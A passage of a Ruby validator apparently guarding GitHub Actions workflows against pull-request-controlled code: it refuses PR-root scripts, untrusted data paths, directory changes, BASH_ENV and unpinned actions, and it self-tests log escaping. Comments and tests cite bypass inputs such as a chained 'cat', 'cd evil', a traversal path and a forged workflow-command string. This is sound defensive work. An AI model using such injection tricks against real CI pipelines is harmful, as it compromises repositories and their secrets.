      # the POST actually passes it, and a check published non-green would make
      # CON-32(a) unsatisfiable for everyone. Assert the payload, not just the
      # environment around it.
      unless scalar(finish_env["HEAD_SHA"]) == "${{ github.event.pull_request.head.sha }}" &&
             finish_run.match?(exact_name) &&
             finish_run.include?('head_sha="$HEAD_SHA"') &&
             finish_run.include?("conclusion=success")
        fail_policy("#{path} job #{job_name} must create #{expected_check_name} in its final step " \
                    "with head_sha=\"$HEAD_SHA\" and conclusion=success")
      end
    end
    # BOUND TO THE FROZEN NAME. Searching every step for the command let the
    # NAMED step be a no-op while the real invocation happened later, with
    # PR-influenced work in between -- a regression introduced when this stopped
    # being a positional index. EXPECTED_STEPS already freezes the name, so use it.
    policy_step_name = "Enforce workflow runner policy from trusted workflow revision"
    policy_step = step_maps.find { |step| scalar(step["name"]) == policy_step_name }
    fail_policy("#{path} job #{job_name} has no #{policy_step_name.inspect} step") unless policy_step
    unless scalar(policy_step["run"])&.include?('ruby .trusted/scripts/workflow_runner_policy_check.rb --self-test "$PWD"')
      fail_policy("#{path} job #{job_name} must invoke the trusted workflow policy before project work")
    end
    step_maps.each do |step|
      run = scalar(step["run"])
      # Two patterns, either refuses (zheref/hatsu#289 item 2): the interpreter-prefixed spelling anywhere on a
      # code line (the original guard, kept whole so nothing it refused is admitted), and the command-position
      # spellings the fixture names (bare, ./, "$PWD"/, env, sudo, exec, eval, command, time, timeout, a
      # dot-source, bash with flags, after ; & | ( { then do else). Comments are prose; a path inside an echo
      # or a git argument is data. The fixture lists every spelling this refuses; it is not every spelling.
      code = code_of(run)
      if code.match?(PR_ROOT_SCRIPT_ANYWHERE) || code.match?(PR_ROOT_SCRIPT_AT_COMMAND)
        fail_policy("#{path} job #{job_name} executes a PR-root script instead of trusted code")
      end
    end
    # Generalised from a single hardcoded basename + positional index: EVERY
    # workflow that carries the pin step is held to sourcing it from trusted data.
    pin_step = step_maps.find { |step| scalar(step["name"]) == TRUSTED_PIN_STEP }
    if pin_step && !code_of(scalar(pin_step["run"])).include?(".trusted/nen/contract.json")
      fail_policy("#{path} must source its executable dependency pin from trusted workflow data")
    end
    # EVERY executable reference to a decision-bearing taxonomy file must be
    # .trusted/-prefixed, in EVERY step. This is what actually closes the bypass:
    # it is not enough that the trusted path appears somewhere, it must be the
    # case that no UNTRUSTED path appears anywhere executable.
    step_maps.each do |step|
      code_of(scalar(step["run"])).lines.each do |line|
        TRUSTED_ONLY_DATA.each do |data|
          offset = 0
          while (index = line.index(data, offset))
            offset = index + data.length
            prefix = line[0...index]
            # A DIAGNOSTIC IS NOT A READ -- but only within its OWN command. See
            # `diagnostic_at?`: a whole-line test would exempt
            # `echo ok; cat nen/gates.json`.
            next if diagnostic_at?(line, index)
            token = prefix[/\S*\z/].to_s
            # CANONICAL FORMS, NOT A SUFFIX. `token.end_with?(".trusted/")` also
            # accepted `attacker.trusted/nen/contract.json` and
            # `../.trusted/nen/contract.json` -- a PR-controlled sibling directory
            # and a traversal, both of which yield a token ending in `.trusted/`
            # and neither of which is the trusted checkout.
            next if token =~ TRUSTED_PREFIX
            fail_policy("#{path} step #{scalar(step["name"]).inspect} reads #{token}#{data} " \
                        "outside the trusted checkout; this job's cwd is the PR head")
          end
        end
      end
    end
    # A RELATIVE `.trusted/` ONLY MEANS SOMETHING IF THE CWD CANNOT MOVE. Without
    # this, a step may `cd` into a PR-controlled directory -- or create its own
    # `.trusted/` -- and every lexical check above still passes while reading
    # PR-supplied data. None of these workflows needs to change directory, so the
    # honest guard is to forbid it outright rather than to model it.
    # CONSERVATIVE, NOT POSITIONAL. Enumerating the places a `cd` can appear has
    # now been wrong twice -- `if cd evil; then` sits behind a keyword the
    # position list did not have. These workflows have no legitimate use for any
    # of these words, so ANY occurrence in executable code is refused. A blunt
    # rule that cannot be sidestepped beats a precise one that can.
    step_maps.each do |step|
      next unless code_of(scalar(step["run"])) =~ /\b(cd|pushd|popd|chdir)\b/
      fail_policy("#{path} step #{scalar(step["name"]).inspect} mentions a directory-changing " \
                  "command; the trusted-path checks are relative and a moved cwd defeats them")
    end
    # `working-directory` does the same thing declaratively, at THREE levels, and
    # was entirely unchecked.
    if root.key?("defaults")
      fail_policy("#{path} sets workflow defaults, which can carry working-directory")
    end
    # A workflow- or job-level `env:` reaches every step, so `BASH_ENV: ./x.sh`
    # there makes bash source a PR-checkout file before even a frozen run body.
    # No workflow here uses either level; each step names its own env.
    fail_policy("#{path} sets workflow-level env, which reaches every step (BASH_ENV)") if root.key?("env")
    jobs.each_value do |node|
      job_map = mapping(node, "#{path} job")
      fail_policy("#{path} job sets working-directory") if job_map.key?("defaults")
      fail_policy("#{path} job sets job-level env, which reaches every step (BASH_ENV)") if job_map.key?("env")
      steps_node = job_map["steps"]
      next unless steps_node.is_a?(Psych::Nodes::Sequence)
      steps_node.children.each do |step_node|
        step_map = mapping(step_node, "#{path} step")
        fail_policy("#{path} step #{scalar(step_map["name"]).inspect} sets working-directory") if step_map.key?("working-directory")
        refuse_env_writes(path, step_map)
        refuse_run_expressions(path, step_map)
      end
    end
    REQUIRED_STEP_ARGS.fetch(basename, {}).each do |step_name, spec|
      step = step_maps.find { |candidate| scalar(candidate["name"]) == step_name }
      fail_policy("#{path} has no step named #{step_name.inspect}") unless step
      # #131's exact next form runs the TypeScript reader from .trusted. That
      # reader fixes --gates and the head pin in source, and the frozen-step
      # comparison above has already checked the whole invocation and env.
      next if step_name == READINESS_VERDICT_STEP && scalar(step["run"]).to_s.strip == READINESS_FROZEN_VERDICT_NEXT.fetch("run")
      # Logical commands: continuation lines joined, so a flag on its own
      # continuation still belongs to the invocation it continues.
      # SEGMENTS, NOT PHYSICAL LINES. `nen pr ready --gates "..."; nen pr ready`
      # is two invocations on one line and only the first carries the flag, so a
      # line-level test passes while the second call falls back to the PR's gates
      # file. Continuations are joined first, then each line is split on the same
      # command separators used elsewhere.
      commands = code_of(scalar(step["run"])).gsub(/\\\n/, " ")
                                             .lines
                                             .flat_map { |line| line.split(/\|\||&&|[;|&]/) }
      # The invocation is matched as a COMMAND, with a boundary, so `pr ready-fake`
      # is not mistaken for `pr ready`.
      invocation = /#{Regexp.escape(spec[:invocation])}(?:\s|\z)/
      invoking = commands.select do |command|
        command =~ invocation && !(command =~ /\A\s*(echo|printf)\b/)
      end
      if invoking.empty?
        fail_policy("#{path} step #{step_name.inspect} does not invoke #{spec[:invocation].inspect}")
      end
      invoking.each do |command|
        next if command.include?(spec[:argument])
        fail_policy("#{path} step #{step_name.inspect} invokes #{spec[:invocation].inspect} " \
                    "without #{spec[:argument]}; nen falls back to <cwd>/nen/gates.json, " \
                    "which in this job is the PR head checkout")
      end
    end
    if creation == :start
      unless scalar(finisher["if"]) == "${{ always() && steps.head_check.outputs.id != '' }}" && scalar(finisher["run"])&.include?("check-runs/${CHECK_ID}") && scalar(finisher["run"])&.include?("status=completed")
        fail_policy("#{path} job #{job_name} must always publish its final exact-head conclusion")
      end
      require_frozen_step(finisher, EXACT_HEAD_FINISH, "#{path} #{scalar(finisher["name"]).inspect}")
    else
      unless scalar(finisher["if"]) == "${{ always() }}" && scalar(finisher["run"])&.include?("status=completed")
        fail_policy("#{path} job #{job_name} must always publish a completed exact-head check, even when an earlier step failed")
      end
    end
    head_checkout = false
    trusted_checkout = false
    step_maps.each_with_index do |step, index|
      next unless scalar(step["uses"])&.start_with?("actions/checkout@")
      with = mapping(step["with"], "#{path} checkout step #{index + 1} with")
      fail_policy("#{path} checkout step #{index + 1} must set persist-credentials: false") unless scalar(with["persist-credentials"]) == "false"
      ref = scalar(with["ref"])
      head_checkout ||= ref == "${{ github.event.pull_request.head.sha }}"
      trusted_checkout ||= trusted_refs_for(triggers.keys.sort).include?(ref)
    end
    fail_policy("#{path} job #{job_name} must checkout the exact event head SHA") unless head_checkout
    unless trusted_checkout
      fail_policy("#{path} job #{job_name} must checkout a trusted revision " \
                  "(#{trusted_refs_for(triggers.keys.sort).join(" or ")}); on pull_request and pull_request_review " \
                  "github.sha can point to PR-controlled code")
    end
  end
end

def validate_unit_tests_workflow(path)
  fail_policy("#{path} must be a regular workflow file") if File.symlink?(path) || !File.file?(path)
  document = Psych.parse_file(path)
  fail_policy("#{path} is empty") unless document && document.root
  reject_duplicate_keys(document.root, path)
  root = mapping(document.root, path)
  triggers = mapping(root.fetch("on") { fail_policy("#{path} has no on mapping") }, "#{path} on")
  digests = UNIT_TESTS_WORKFLOW_SHA256_BY_TRIGGERS[triggers.keys.sort]
  fail_policy("#{path} must use pull_request, optionally with push to main") unless digests
  if triggers.key?("push")
    push = mapping(triggers.fetch("push"), "#{path} on.push")
    branches = sequence(push.fetch("branches") { fail_policy("#{path} push has no branches filter") }, "#{path} on.push.branches")
    fail_policy("#{path} push must target only main") unless push.keys == ["branches"] && branches == ["main"]
  end
  permissions = mapping(root.fetch("permissions") { fail_policy("#{path} has no permissions") }, "#{path} permissions")
  fail_policy("#{path} must have only contents: read") unless permissions.keys == ["contents"] && scalar(permissions["contents"]) == "read"
  jobs = mapping(root.fetch("jobs") { fail_policy("#{path} has no jobs") }, "#{path} jobs")
  fail_policy("#{path} must have only unit-tests job") unless jobs.keys == ["unit-tests"]
  job = mapping(jobs.fetch("unit-tests"), "#{path} unit-tests")
  fail_policy("#{path} must use ubuntu-latest") unless scalar(job["runs-on"]) == HOSTED_RUNNER
  fail_policy("#{path} has changed from the staged, reviewed read-only test job") unless
    digests.include?(Digest::SHA256.file(path).hexdigest)
end

# --- validate_release_workflow PATH ------------------------------------------
# The release notifier's shape (RELEASE_WORKFLOWS above), each property named
# before the digest so a refusal says which one moved: the `published` release
# trigger alone; no GITHUB_TOKEN permission at workflow or job level; a
# non-cancelling group; exactly one hosted job with a bound, whose `if:` is
# exactly RELEASE_JOB_GUARD (repository, not draft, not prerelease) and whose
# `environment:` is exactly RELEASE_ENVIRONMENT, a plain scalar; no
# continue-on-error and no step `if:` but the refused-mint reporter's; one mint
# step whose `with:` is exactly RELEASE_MINT_WITH (owner, repositories,
# permission-contents write, no skip-token-revoke); a credential check that
# fails the job; exactly one `gh api` call, to RELEASE_DISPATCH_TARGET with
# event_type source-released; every action pinned to a full commit SHA; and no
# expression or $GITHUB_ENV write in any run. Then the frozen structure: the
# root and job keys exactly (no env:, no defaults:), the four steps in order
# with their exact keys, env: maps and shell: bash, the mint action's exact pin
# (RELEASE_MINT_ACTION_PIN) and each run: script by its own sha256, so neither
# the credential check nor the send can be rewritten inside its script. The
# full-file digest is the outer pin: its refusal prints the observed sha256 to
# review. What it alone holds: comments, the workflow name, the concurrency
# group's text, the timeout's value and the job-level runner label's spelling.
def validate_release_workflow(path)
  fail_policy("#{path} must be a regular workflow file") if File.symlink?(path) || !File.file?(path)
  document = Psych.parse_file(path)
  fail_policy("#{path} is empty") unless document && document.root
  reject_duplicate_keys(document.root, path)
  root = mapping(document.root, path)
  triggers = mapping(root.fetch("on") { fail_policy("#{path} has no on mapping") }, "#{path} on")
  fail_policy("#{path} must run on release only") unless triggers.keys == ["release"]
  release = mapping(triggers["release"], "#{path} on.release")
  fail_policy("#{path} must run on release types [published] only") unless
    release.keys == ["types"] && sequence(release["types"], "#{path} on.release.types") == ["published"]
  permissions = mapping(root.fetch("permissions") { fail_policy("#{path} has no permissions") }, "#{path} permissions")
  fail_policy("#{path} must hold no GITHUB_TOKEN permission (permissions: {})") unless permissions.empty?
  concurrency = mapping(root.fetch("concurrency") { fail_policy("#{path} has no concurrency block") }, "#{path} concurrency")
  fail_policy("#{path} concurrency must be a group with cancel-in-progress: false") unless
    concurrency.keys == %w[group cancel-in-progress] && scalar(concurrency["cancel-in-progress"]) == "false"
  jobs = mapping(root.fetch("jobs") { fail_policy("#{path} has no jobs") }, "#{path} jobs")
  fail_policy("#{path} must have only the notify job") unless jobs.keys == ["notify"]
  job = mapping(jobs["notify"], "#{path} notify")
  fail_policy("#{path} job notify must not declare permissions") if job.key?("permissions")
  fail_policy("#{path} job notify's if: must be exactly the release guard (repository, not draft, not prerelease): #{RELEASE_JOB_GUARD}") unless
    job["if"].is_a?(Psych::Nodes::Scalar) && scalar(job["if"]) == RELEASE_JOB_GUARD
  fail_policy("#{path} job notify must not declare continue-on-error") if job.key?("continue-on-error")
  environment = job["environment"]
  plain = environment.is_a?(Psych::Nodes::Scalar) && environment.style == Psych::Nodes::Scalar::PLAIN &&
          environment.tag.nil? && environment.anchor.nil?
  found = if environment.nil? then "none"
          elsif !environment.is_a?(Psych::Nodes::Scalar) then "a mapping, a list or an alias"
          elsif plain then scalar(environment).inspect
          else "#{scalar(environment).inspect}, quoted, tagged, anchored or a block scalar"
          end
  fail_policy("#{path} job notify's environment: must be exactly #{RELEASE_ENVIRONMENT}, a plain scalar (found #{found}): " \
              "the Jiraiya App secrets belong in that environment alone, which the maintainer restricts to v* tags") unless
    plain && scalar(environment) == RELEASE_ENVIRONMENT
  fail_policy("#{path} must use ubuntu-latest") unless
    job["runs-on"].is_a?(Psych::Nodes::Scalar) && scalar(job["runs-on"]) == HOSTED_RUNNER
  validate_timeout(path, "notify", job)
  step_nodes = job["steps"]
  fail_policy("#{path} job notify must list steps") unless step_nodes.is_a?(Psych::Nodes::Sequence)
  steps = step_nodes.children.each_with_index.map { |node, index| mapping(node, "#{path} notify step #{index}") }
  runs = []
  mints = []
  steps.each do |step|
    name = scalar(step["name"])
    refuse_run_expressions(path, step)
    refuse_env_writes(path, step)
    fail_policy("#{path} step #{name.inspect} must not declare continue-on-error") if step.key?("continue-on-error")
    if step.key?("if")
      fail_policy("#{path} step #{name.inspect} carries an if:; only the refused-mint reporter may, exactly #{RELEASE_REFUSED_STEP_IF}") unless
        scalar(step["if"]) == RELEASE_REFUSED_STEP_IF && step.key?("run") && !scalar(step["run"]).to_s.include?("gh ")
    end
    runs << scalar(step["run"]).to_s if step.key?("run")
    next unless step.key?("uses")
    uses = scalar(step["uses"]).to_s
    fail_policy("#{path} step #{name.inspect} must pin #{uses.inspect} to a full commit sha") unless
      uses.match?(%r{\A[\w.-]+/[\w.-]+@[0-9a-f]{40}\z})
    mints << step if uses.start_with?(RELEASE_MINT_ACTION)
  end
  fail_policy("#{path} must mint exactly one token with #{RELEASE_MINT_ACTION}") unless mints.length == 1
  with = mapping(mints.first["with"] || fail_policy("#{path} mint step has no with:"), "#{path} mint step with")
  extra = with.keys - RELEASE_MINT_WITH.keys
  fail_policy("#{path} mint step's with: carries #{extra.join(", ")}; only #{RELEASE_MINT_WITH.keys.join(", ")} are admitted") unless extra.empty?
  value = ->(key) { with[key] ? scalar(with[key]) : nil }
  fail_policy("#{path} mint step must read the Jiraiya App secrets (app-id, private-key)") unless
    value.call("app-id") == RELEASE_MINT_WITH["app-id"] && value.call("private-key") == RELEASE_MINT_WITH["private-key"]
  fail_policy("#{path} mint step's owner must be exactly zheref") unless value.call("owner") == "zheref"
  fail_policy("#{path} mint step's repositories must be exactly bankai-site") unless value.call("repositories") == "bankai-site"
  fail_policy("#{path} mint step must ask for permission-contents: write, and only it") unless value.call("permission-contents") == "write"
  credential = steps.find { |step| scalar(step["name"]) == RELEASE_CREDENTIAL_STEP }
  fail_policy("#{path} credential check #{RELEASE_CREDENTIAL_STEP.inspect} must fail the job (exit 1) when a secret is missing") unless
    credential && scalar(credential["run"]).to_s.match?(/^\s*exit 1$/)
  calls = runs.sum { |run| run.scan(/\bgh\s+api\b/).length }
  fail_policy("#{path} must send exactly one gh api call (found #{calls})") unless calls == 1
  targets = runs.flat_map { |run| run.scan(%r{repos/[^\s"']+/dispatches}) }
  fail_policy("#{path} dispatch target must be exactly #{RELEASE_DISPATCH_TARGET}") unless targets == [RELEASE_DISPATCH_TARGET]
  fail_policy("#{path} dispatch must send event_type source-released") unless runs.any? { |run| run.include?('{event_type: "source-released"') }
  # The frozen structure (RELEASE_ROOT_KEYS .. RELEASE_STEPS), each with its own refusal.
  fail_policy("#{path} top-level keys must be exactly #{RELEASE_ROOT_KEYS.join(", ")} (no env:, no defaults:; found #{root.keys.join(", ")})") unless
    root.keys.sort == RELEASE_ROOT_KEYS.sort
  fail_policy("#{path} job notify's keys must be exactly #{RELEASE_JOB_KEYS.join(", ")} (found #{job.keys.join(", ")})") unless
    job.keys.sort == RELEASE_JOB_KEYS.sort
  names = steps.map { |step| scalar(step["name"]) }
  fail_policy("#{path} job notify's steps must be exactly, in order: #{RELEASE_STEPS.map { |want| want["name"] }.join(" / ")}") unless
    names == RELEASE_STEPS.map { |want| want["name"] }
  steps.zip(RELEASE_STEPS).each do |step, want|
    name = want["name"]
    fail_policy("#{path} step #{name.inspect} may carry only #{want["keys"].join(", ")} (found #{step.keys.join(", ")})") unless
      step.keys.sort == want["keys"].sort
    if want.key?("env")
      env = mapping(step["env"], "#{path} step #{name.inspect} env").transform_values { |node| scalar(node) }
      fail_policy("#{path} step #{name.inspect} env: must be exactly #{want["env"].keys.join(", ")} with their reviewed values") unless env == want["env"]
    end
    if want["keys"].include?("shell")
      fail_policy("#{path} step #{name.inspect} must run under shell: bash") unless scalar(step["shell"]) == "bash"
    end
    if want.key?("run_sha256")
      observed = Digest::SHA256.hexdigest(scalar(step["run"]).to_s)
      fail_policy("#{path} step #{name.inspect} run: has changed from its reviewed script (sha256 #{observed})") unless observed == want["run_sha256"]
    end
  end
  fail_policy("#{path} the mint step must use exactly #{RELEASE_MINT_ACTION_PIN}") unless scalar(mints.first["uses"]) == RELEASE_MINT_ACTION_PIN
  observed = Digest::SHA256.file(path).hexdigest
  fail_policy("#{path} has changed from the staged, reviewed release notifier (sha256 #{observed}); a reviewed edit " \
              "adds that digest to RELEASE_WORKFLOW_SHA256 in a pull request that lands on main before the edit " \
              "(docs/GATE-CONFIGURATION.md, the release notifier)") unless
    RELEASE_WORKFLOW_SHA256.fetch(File.basename(path)).include?(observed)
end

def validate_repo(root, announce: true)
  paths = Dir.glob(File.join(root, ".github/workflows/*.{yml,yaml}")).sort
  fail_policy("#{root} has no workflows") if paths.empty?
  basenames = paths.map { |path| File.basename(path) }
  PORTABLE_HOSTED_ALIASES.each do |replacement, original|
    if basenames.include?(original) && basenames.include?(replacement)
      fail_policy("#{root} carries both #{original} and #{replacement}; install exactly one path for this guard")
    end
  end
  installed = basenames.map { |name| PORTABLE_HOSTED_ALIASES.fetch(name, name) }
  missing = (PORTABLE_HOSTED_WORKFLOWS + REQUIRED_UNIT_TEST_WORKFLOWS + REQUIRED_RELEASE_WORKFLOWS) - installed
  fail_policy("#{root} is missing required workflows: #{missing.join(', ')}") unless missing.empty?
  unknown = basenames - KNOWN_WORKFLOWS
  fail_policy("#{root} carries undeclared workflow(s): #{unknown.join(', ')} — every workflow under .github/workflows/ needs a declared policy entry before it can be trusted") unless unknown.empty?
  paths.each do |path|
    if (PENDING_UNIT_TEST_WORKFLOWS + REQUIRED_UNIT_TEST_WORKFLOWS).include?(File.basename(path))
      validate_unit_tests_workflow(path)
    elsif RELEASE_WORKFLOWS.include?(File.basename(path))
      validate_release_workflow(path)
    elsif BUILDER_WORKFLOWS.include?(File.basename(path))
      guard = basenames.include?(File.basename(REGENERATE_RENAMED_GUARD_PATH)) ? REGENERATE_RENAMED_GUARD_PATH : REGENERATE_GUARD_PATH
      validate_builder_workflow(path, guard)
    else
      validate_workflow(path, hatsu: File.file?(File.join(root, "templates/pr-readiness.yml")))
    end
  end
  # Printed only when explicitly announced (the final, real invocation
  # outside self-test): self-test's OWN internal validate_repo(tmp) calls run
  # against a scratch copy mid-mutation, before the negative fixtures below
  # have even run, so a pass line from one of them read as the script's
  # verdict -- and, on a File.read encoding crash further down self_test, as
  # a pass line printed just before the process died with no verdict at all
  # (QA-21).
  puts "workflow-runner-policy: #{paths.length} workflows structurally valid" if announce
end

# --- validate_builder_workflow PATH -----------------------------------------
# The lighter pipeline for a push-to-main / workflow_dispatch BUILDER
# (currently only surface-mirror-regenerate.yml). It shares no PR checkout
# with a pull request, so it carries none of `validate_workflow`'s
# `.trusted/`-split machinery — there is no untrusted copy to defend against,
# because this job's cwd is `main` itself, checked out directly. What it MUST
# still prove: an exact, frozen trigger/permission/step shape; a bounded,
# non-cancelling concurrency group; and that it never pushes straight to
# `main` — every change to `surfaces/` reaches `main` only through the pull
# request this job opens, which `surface-mirror-check` then judges exactly
# like any other.
def validate_builder_workflow(path, installed_guard)
  document = Psych.parse_file(path)
  fail_policy("#{path} is empty or carries no YAML document") unless document && document.root
  reject_duplicate_keys(document.root, path)
  root = mapping(document.root, path)
  basename = File.basename(path)

  triggers = mapping(root.fetch("on") { fail_policy("#{path} has no on mapping") }, "#{path} on")
  expected_triggers = BUILDER_TRIGGERS.fetch(basename)
  fail_policy("#{path} trigger set changed") unless triggers.keys.sort == expected_triggers.keys.sort
  expected_triggers.each do |event, expected|
    trigger_node = triggers[event]
    if expected.nil?
      empty = trigger_node.is_a?(Psych::Nodes::Mapping) && trigger_node.children.empty?
      empty ||= trigger_node.is_a?(Psych::Nodes::Scalar) && scalar(trigger_node).nil?
      fail_policy("#{path} #{event} must declare nothing") unless empty
      next
    end
    trigger = mapping(trigger_node, "#{path} #{event}")
    fail_policy("#{path} #{event} has unexpected keys") unless trigger.keys.sort == expected.keys.sort
    expected.each do |key, expected_value|
      actual_value = sequence(trigger.fetch(key) { fail_policy("#{path} #{event} has no #{key}") }, "#{path} #{event} #{key}")
      if event == "push" && key == "paths"
        expected_value = expected_value.map { |input| input == REGENERATE_GUARD_PATH ? installed_guard : input }
      end
      fail_policy("#{path} #{event} #{key} changed") unless actual_value == expected_value
    end
  end

  permissions = mapping(root.fetch("permissions") { fail_policy("#{path} has no permissions mapping") }, "#{path} permissions")
  expected_permissions = BUILDER_PERMISSIONS.fetch(basename)
  fail_policy("#{path} permissions changed") unless permissions.keys.sort == expected_permissions.keys.sort
  expected_permissions.each do |name, level|
    fail_policy("#{path} permissions.#{name} must be #{level}") unless scalar(permissions[name]) == level
  end

  validate_concurrency(path, root)

  jobs = mapping(root.fetch("jobs") { fail_policy("#{path} has no jobs mapping") }, "#{path} jobs")
  expected_job = EXPECTED_JOBS.fetch(basename)
  fail_policy("#{path} job id must be exactly #{expected_job}") unless jobs.keys == [expected_job]
  job = mapping(jobs[expected_job], "#{path} job #{expected_job}")

  # NO same-repository guard: `github.event.pull_request` does not exist on
  # `push`/`workflow_dispatch`, so the PR-targeting guard is not merely absent
  # here, it is inapplicable — a job condition referencing it would be null on
  # every event and therefore always skip.
  fail_policy("#{path} job #{expected_job} must not carry an if guard") if job.key?("if")

  runner = scalar(job.fetch("runs-on") { fail_policy("#{path} job #{expected_job} has no runs-on") })
  fail_policy("#{path} job #{expected_job} uses an unapproved runner #{runner.inspect}") unless runner == HOSTED_RUNNER

  fail_policy("#{path} job #{expected_job} must inherit workflow permissions") if job.key?("permissions")

  validate_timeout(path, expected_job, job)

  steps_node = job.fetch("steps") { fail_policy("#{path} job #{expected_job} has no steps") }
  fail_policy("#{path} job #{expected_job} steps must be a sequence") unless steps_node.is_a?(Psych::Nodes::Sequence)
  step_maps = steps_node.children.each_with_index.map { |node, index| mapping(node, "#{path} job #{expected_job} step #{index + 1}") }
  step_names = step_maps.map { |step| scalar(step["name"]) }
  fail_policy("#{path} job #{expected_job} step set or order changed") unless ALLOWED_STEP_SHAPES.fetch(basename).include?(step_names)
  refuse_unadmitted_step_shapes(path, expected_job, job, step_maps, BUILDER_JOB_KEYS, extra_uses: PULL_REQUEST_USES)
  begin
    # Every step but the pull request step, in its one admitted form
    # (REGENERATE_FROZEN_STEPS, zheref/hatsu#190), the cleanup step included.
    # The digest step selects its bootstrap's form (hanten on #230): beside it
    # the bootstrap prints only the path, and a version printed there is the
    # old order, the binary run before it was checked.
    digest_name, digest_frozen = NEN_DIGEST_STEPS.fetch(basename)
    carries_digest = step_names.include?(digest_name)
    bootstrap_step = step_maps.find { |step| scalar(step["name"]).to_s.start_with?("Bootstrap nen at ") }
    if carries_digest && bootstrap_step && scalar(bootstrap_step["run"]).to_s.include?("--version")
      fail_policy("#{path} step #{scalar(bootstrap_step["name"]).inspect} runs the bootstrapped nen (--version) before #{digest_name.inspect} has checked it")
    end
    frozen_steps = REGENERATE_SCRIPT_FROZEN_STEPS
    frozen_steps = frozen_steps.merge(scalar(bootstrap_step["name"]) => NEN_BOOTSTRAP_NEXT) if carries_digest && bootstrap_step
    frozen_steps.each do |name, frozen|
      frozen = digest_frozen if name == digest_name # the digest step's form (NEN_DIGEST_STEPS)
      frozen = [frozen, frozen.merge("uses" => READINESS_RENDERED_CHECKOUT)] if name == "Checkout main"
      require_frozen_step(step_maps.find { |step| scalar(step["name"]) == name }, frozen, "#{path} #{name.inspect}")
    end
    if carries_digest
      require_frozen_step(step_maps.find { |step| scalar(step["name"]) == digest_name }, digest_frozen, "#{path} #{digest_name.inspect}")
    end
    pr_with_id = step_maps.find { |step| scalar(step["name"]) == "Open a pull request with the regenerated mirrors" }
    unless pr_with_id && scalar(pr_with_id["id"]) == REGENERATE_PR_STEP_ID
      fail_policy("#{path} the pull request step must carry id: #{REGENERATE_PR_STEP_ID} for the cleanup condition to read")
    end
    # continue-on-error on the PR step keeps the job green when it fails, so
    # `failure()` never holds and the cleanup never runs: the branch strands
    # silently, the toggle unnamed (hanten, Nobunaga N25).
    if pr_with_id.key?("continue-on-error")
      fail_policy("#{path} the pull request step must not carry continue-on-error, which keeps the cleanup step from ever running")
    end
  end

  fail_policy("#{path} sets workflow defaults, which can carry working-directory") if root.key?("defaults")
  fail_policy("#{path} job sets working-directory") if job.key?("defaults")
  fail_policy("#{path} sets workflow-level env, which reaches every step (BASH_ENV)") if root.key?("env")
  fail_policy("#{path} job sets job-level env, which reaches every step (BASH_ENV)") if job.key?("env")
  step_maps.each do |step|
    code = code_of(scalar(step["run"]))
    fail_policy("#{path} step #{scalar(step["name"]).inspect} sets working-directory") if step.key?("working-directory")
    refuse_env_writes(path, step)
    refuse_run_expressions(path, step)
    if code =~ /\bgit\s+push\b/
      fail_policy("#{path} step #{scalar(step["name"]).inspect} pushes directly with git — this builder must only open a pull request onto bot/surface-mirror-regenerate")
    end
    if code =~ /\b(cd|pushd|popd|chdir)\b/
      fail_policy("#{path} step #{scalar(step["name"]).inspect} mentions a directory-changing command")
    end
  end

  pr_step_name = "Open a pull request with the regenerated mirrors"
  pr_step = step_maps.find { |step| scalar(step["name"]) == pr_step_name }
  fail_policy("#{path} has no #{pr_step_name.inspect} step") unless pr_step
  uses = scalar(pr_step["uses"])
  fail_policy("#{path} #{pr_step_name.inspect} must pin peter-evans/create-pull-request by a full 40-character commit SHA") unless uses =~ %r{\Apeter-evans/create-pull-request@[0-9a-f]{40}\z}
  fail_policy("#{path} #{pr_step_name.inspect} must run only when drift was detected") unless scalar(pr_step["if"]) == "steps.drift.outputs.dirty == 'true'"
  pr_with = mapping(pr_step["with"], "#{path} #{pr_step_name} with")
  fail_policy("#{path} #{pr_step_name.inspect} must target bot/surface-mirror-regenerate, never main") unless scalar(pr_with["branch"]) == "bot/surface-mirror-regenerate"
  fail_policy("#{path} #{pr_step_name.inspect} may carry only #{REGENERATE_PR_KEYS.join(", ")}") unless pr_step.keys.sort == REGENERATE_PR_KEYS.sort
  unless pr_with.keys.sort == REGENERATE_PR_WITH.keys.sort
    fail_policy("#{path} #{pr_step_name.inspect} with must carry exactly #{REGENERATE_PR_WITH.keys.join(", ")}")
  end
  REGENERATE_PR_WITH.each do |input, want|
    value = scalar(pr_with[input])
    next if want.nil? ? value.is_a?(String) : value == want
    fail_policy("#{path} #{pr_step_name.inspect} with #{input} must be exactly the frozen form")
  end

  checkout_steps = step_maps.select { |step| scalar(step["uses"])&.start_with?("actions/checkout@") }
  fail_policy("#{path} must checkout main") unless checkout_steps.any? { |step| scalar(mapping(step["with"], "#{path} checkout with")["ref"]) == "main" }
end

def self_test(root)
  RUNNER_DEFAULTS.each do |defaults|
    fail_policy("self-test: default runner labels were admitted") if approved_runner?(defaults)
    fail_policy("self-test: pool-own runner label was refused") unless approved_runner?(defaults + ["pool-ci"])
  end
  fail_policy("self-test: desktop pool label was refused") unless approved_runner?(WINDOWS_RUNNER + %w[desktop pool-ui])
  fail_policy("self-test: desktop without pool label was admitted") if approved_runner?(WINDOWS_RUNNER + ["desktop"])
  fail_policy("self-test: bare self-hosted was admitted") if approved_runner?("self-hosted")
  # fail_policy prints PR-controlled names escaped: no raw newline can start a
  # log line with a workflow command (hanten on step two, Feitan SEC-7).
  begin
    real_stderr = $stderr
    $stderr = StringIO.new
    begin
      fail_policy("x\n::warning title=forged::y.yml\r")
    rescue SystemExit
      nil
    end
    printed = $stderr.string
  ensure
    $stderr = real_stderr
  end
  fail_policy("self-test: fail_policy printed a raw control character") unless printed.lines.length == 1 && !printed.chomp.match?(/[\x00-\x1f]/)
  # fixture_code against the quoting that hides a comment: each input as bash
  # reads it, the comment's text dropped and its `#` kept (hanten on #136).
  {
    %q{echo "a # b" # c} => %q{echo "a # b" #},
    %q{echo $'it\'s' # c} => %q{echo $'it\'s' #},
    %Q{cat <<'EOF'\nit's # data\nEOF\n# c\ntrue} => %Q{cat <<'EOF'\nit's # data\nEOF\n#\ntrue},
    %Q{cat <<-EOF\n\tit's\n\tEOF\necho ok # c} => %Q{cat <<-EOF\n\tit's\n\tEOF\necho ok #},
    %q{cat <<< "it's" # c} => %q{cat <<< "it's" #},
    %q{x=${#y} # c} => %q{x=${#y} #}
  }.each do |input, want|
    got = fixture_code(input)
    fail_policy("self-test: fixture_code read #{input.inspect} as #{got.inspect}, not #{want.inspect}") unless got == want
  end
  fail_policy("same-repository predicate rejected owner head") unless same_repository?("zheref/hatsu", "zheref/hatsu")
  fail_policy("same-repository predicate admitted fork") if same_repository?("zheref/hatsu", "fork/hatsu")
